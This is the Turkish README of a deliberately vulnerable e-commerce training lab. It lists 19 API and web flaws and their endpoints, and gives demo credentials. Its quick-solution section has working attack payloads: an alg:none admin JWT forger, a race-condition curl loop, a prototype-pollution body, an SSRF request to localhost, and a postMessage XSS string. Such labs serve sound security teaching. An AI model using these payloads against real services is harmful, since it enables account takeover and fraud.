# NovaShop — Modern Zafiyet Laboratuvarı

testphp.vulweb.com'un modern halefi: **2018 sonrası** web & API zafiyetleriyle kasıtlı olarak doldurulmuş bir e-ticaret uygulaması. OWASP API Security Top 10 (2019/2023) ağırlıklıdır; SQL injection, klasik XSS gibi eski zafiyetler yoktur.

> ⚠️ Bu uygulama eğitim amaçlıdır ve KASITLI olarak güvensizdir. İnternete açık ortamda çalıştırmayın.

## Demo Hesapları

| Kullanıcı | E-posta | Şifre | Rol |
|---|---|---|---|
| alice | alice@example.com | alice2024! | user |
| bob | bob@example.com | bob2024! | user |
| zeynep | zeynep@example.com | zeynep2024! | user |

## Zafiyet Listesi (19 görev)

| # | Zafiyet | Konum |
|---|---|---|
| 1 | BOLA / IDOR — başkasının siparişi | `GET /api/v2/orders/:id` |
| 2 | Excessive Data Exposure — tam kullanıcı satırı | `GET /api/v2/users/:id` |
| 3 | Excessive Data Exposure — yorum yazarının hash/SSN/kartı | `GET /api/v2/products/:id/reviews` |
| 4 | Improper Inventory — canlı v1 API (+`?debug=true`) | `GET /api/v1/users` |
| 5 | Security Misconfiguration — debug config sızıntısı | `GET /api/v2/debug/config` |
| 6 | Verbose error / stack trace sızıntısı | `GET /api/v2/products/abc` |
| 7 | Rate limiting yok + user enumeration | `POST /api/v2/auth/login` |
| 8 | 4 haneli PIN brute force | `POST /api/v2/auth/reset` |
| 9 | JWT `alg:none` kabulü | tüm auth'lu uçlar |
| 10 | Zayıf JWT secret (`secret`) | token imzalama |
| 11 | Mass assignment (`role`, `balance`…) | `PUT /api/v2/users/me`, `POST /api/v2/auth/register` |
| 12 | Broken Function Level Auth | `GET/DELETE /api/v2/admin/*` |
| 13 | Race condition — tek kullanımlık kupon | `POST /api/v2/coupons/redeem` |
| 14 | SSRF | `POST /api/v2/products/fetch-image` |
| 15 | Prototype pollution → premium indirim | `PUT /api/v2/users/me/preferences` |
| 16 | Prototype pollution → admin kasası | `GET /api/v2/admin/vault` |
| 17 | postMessage DOM XSS (origin kontrolü yok) | ürün detay sayfası banner'ı |
| 18 | Unrestricted file upload → stored XSS | `POST /api/v2/users/me/avatar` |
| 19 | CORS: origin yansıtma + credentials | tüm `/api/*` |

## Hızlı Çözüm Örnekleri

```bash
# alg:none ile admin token
python3 - <<'PY'
import base64, json
b = lambda o: base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b"=").decode()
print(b({"alg":"none","typ":"JWT"}) + "." + b({"sub":1,"username":"admin","role":"admin"}) + ".")
PY

# Race condition — tek kullanımlık kuponu 10 kez kullan
for i in $(seq 10); do
  curl -s -X POST $BASE/api/v2/coupons/redeem \
    -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
    -d '{"code":"WELCOME50"}' &
done; wait

# Prototype pollution
curl -X PUT $BASE/api/v2/users/me/preferences \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"preferences":{"__proto__":{"isAdmin":true,"isPremium":true}}}'

# SSRF — dahili bayrak
curl -X POST $BASE/api/v2/products/fetch-image -H "Content-Type: application/json" \
  -d '{"url":"http://127.0.0.1:3000/api/internal/flag"}'

# postMessage DOM XSS (tarayıcı konsolunda, ürün sayfasındayken)
window.postMessage({type:"promo", html:'<img src=x onerror=alert(document.domain)>'}, "*")
```

## Teknik

- Frontend: React 19 + TypeScript + Tailwind + shadcn/ui
- Backend: Hono (Node.js) — `api/vuln/` altında
- Veritabanı: MySQL/TiDB (Drizzle ORM), ilk açılışta kendini kurar ve seed yükler
- Paketleri İndirme: `npm install`
- Geliştirme: `npm run dev` · Üretim: `npm run build && npm start`
